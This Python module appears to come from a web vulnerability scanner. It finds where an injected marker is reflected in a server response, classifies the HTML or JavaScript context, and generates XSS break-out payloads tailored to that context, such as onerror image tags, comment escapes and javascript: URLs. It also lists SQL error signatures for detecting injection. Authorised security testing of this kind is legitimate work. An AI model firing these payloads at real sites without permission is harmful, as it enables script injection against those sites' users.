"""
M03-02 — Reflection & Parser Context Inspector  [P1].

"Analyse server responses to identify the exact sink context (HTML tag vs. JS string vs.
SQL clause vs. URL parser) and dynamically mutate payloads to bypass basic filters."

We inject a unique, harmless MARKER (e.g. rT9f3Qz) first, look at WHERE it is reflected,
and only THEN pick an XSS payload shaped for that exact context. This is what separates a
real engine from a scanner that fires the same <script>alert(1)</script> at everything.

The inspector is deterministic and explainable: each detected context comes with the
surrounding snippet (the evidence) and the recommended break-out.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from enum import Enum


class SinkContext(str, Enum):
    HTML_TEXT = "html_text"                 # ...>MARKER<...
    HTML_ATTR_DOUBLE = "html_attr_double"   # attr="...MARKER..."
    HTML_ATTR_SINGLE = "html_attr_single"   # attr='...MARKER...'
    HTML_ATTR_UNQUOTED = "html_attr_unquoted"
    INLINE_JS_STRING = "inline_js_string"   # inside <script> "...MARKER..."
    INLINE_JS_RAW = "inline_js_raw"         # inside <script> ...MARKER...
    HTML_COMMENT = "html_comment"           # <!-- MARKER -->
    URL_ATTR = "url_attr"                   # href/src="MARKER"
    JSON_VALUE = "json_value"
    NOT_REFLECTED = "not_reflected"


# Common DB error signatures -> tells us a value landed in a SQL clause (SQLi context).
_SQL_ERROR_SIGNATURES = [
    r"you have an error in your sql syntax",
    r"unclosed quotation mark after the character string",
    r"sqlite3?\.(OperationalError|Warning)",
    r"SQLITE_ERROR",
    r"near \".*\": syntax error",
    r"psql:.*ERROR",
    r"pg_query\(\)",
    r"ORA-\d{5}",
    r"Microsoft OLE DB Provider for SQL Server",
    r"Warning.*mysqli?",
]


@dataclass
class Reflection:
    context: SinkContext
    snippet: str
    recommended_payload: str
    explanation: str


def _ctx_window(body: str, idx: int, marker: str, pad: int = 40) -> str:
    start = max(0, idx - pad)
    end = min(len(body), idx + len(marker) + pad)
    return body[start:end].replace("\n", " ")


def looks_like_sql_error(body: str) -> tuple[bool, str]:
    low = body.lower()
    for sig in _SQL_ERROR_SIGNATURES:
        m = re.search(sig, body, re.IGNORECASE)
        if m:
            return True, m.group(0)
    # generic fallback
    if "sql" in low and "error" in low:
        return True, "generic sql error text"
    return False, ""


def _in_script_block(body: str, idx: int) -> bool:
    """Is position idx inside a <script>...</script> block?"""
    opens = [m.end() for m in re.finditer(r"<script\b[^>]*>", body[:idx], re.IGNORECASE)]
    closes = [m.start() for m in re.finditer(r"</script>", body[:idx], re.IGNORECASE)]
    return len(opens) > len(closes)


def xss_payload_for(context: SinkContext, beacon_js: str) -> str:
    """Return an XSS payload shaped to break out of `context` and run `beacon_js`."""
    script = f"<script>{beacon_js}</script>"
    img = f"<img src=x onerror=\"{beacon_js}\">"
    if context == SinkContext.HTML_TEXT:
        return script
    if context == SinkContext.HTML_COMMENT:
        return f"--><script>{beacon_js}</script><!--"
    if context == SinkContext.HTML_ATTR_DOUBLE:
        return f"\"><img src=x onerror=\"{beacon_js}\">"
    if context == SinkContext.HTML_ATTR_SINGLE:
        return f"'><img src=x onerror='{beacon_js}'>"
    if context == SinkContext.HTML_ATTR_UNQUOTED:
        return f" onmouseover={beacon_js} x="
    if context == SinkContext.INLINE_JS_STRING:
        return f"\";{beacon_js};//"
    if context == SinkContext.INLINE_JS_RAW:
        return f"{beacon_js};"
    if context == SinkContext.URL_ATTR:
        return f"javascript:{beacon_js}"
    # default
    return img


def inspect(body: str, marker: str) -> list[Reflection]:
    """Find every reflection of `marker` and classify its sink context."""
    results: list[Reflection] = []
    if not body or marker not in body:
        return [Reflection(SinkContext.NOT_REFLECTED, "", "", "marker not reflected in response")]

    for m in re.finditer(re.escape(marker), body):
        idx = m.start()
        window = _ctx_window(body, idx, marker)
        before = body[:idx]
        char_before = before[-1] if before else ""

        if _in_script_block(body, idx):
            # inside <script>. quoted string or raw?
            if char_before in ("'", '"', "`"):
                ctx = SinkContext.INLINE_JS_STRING
                expl = "reflected inside a quoted JS string in a <script> block"
            else:
                ctx = SinkContext.INLINE_JS_RAW
                expl = "reflected as raw JS inside a <script> block"
        else:
            # inside a tag attribute?
            # find the last '<' and last '>' before idx
            last_open = before.rfind("<")
            last_close = before.rfind(">")
            inside_tag = last_open > last_close
            if inside_tag:
                tag_text = before[last_open:]
                # URL-ish attribute?
                if re.search(r'(href|src|action|formaction)\s*=\s*["\']?[^"\']*$',
                             tag_text, re.IGNORECASE):
                    ctx = SinkContext.URL_ATTR
                    expl = "reflected inside a URL attribute (href/src)"
                elif re.search(r'=\s*"[^"]*$', tag_text):
                    ctx = SinkContext.HTML_ATTR_DOUBLE
                    expl = 'reflected inside a double-quoted attribute'
                elif re.search(r"=\s*'[^']*$", tag_text):
                    ctx = SinkContext.HTML_ATTR_SINGLE
                    expl = "reflected inside a single-quoted attribute"
                else:
                    ctx = SinkContext.HTML_ATTR_UNQUOTED
                    expl = "reflected inside an unquoted attribute"
            elif "<!--" in before[-200:] and "-->" not in before[before.rfind("<!--"):idx]:
                ctx = SinkContext.HTML_COMMENT
                expl = "reflected inside an HTML comment"
            else:
                ctx = SinkContext.HTML_TEXT
                expl = "reflected in HTML text between tags"

        results.append(
            Reflection(
                context=ctx,
                snippet=window,
                recommended_payload=xss_payload_for(ctx, "__BEACON__"),
                explanation=expl,
            )
        )
    return results
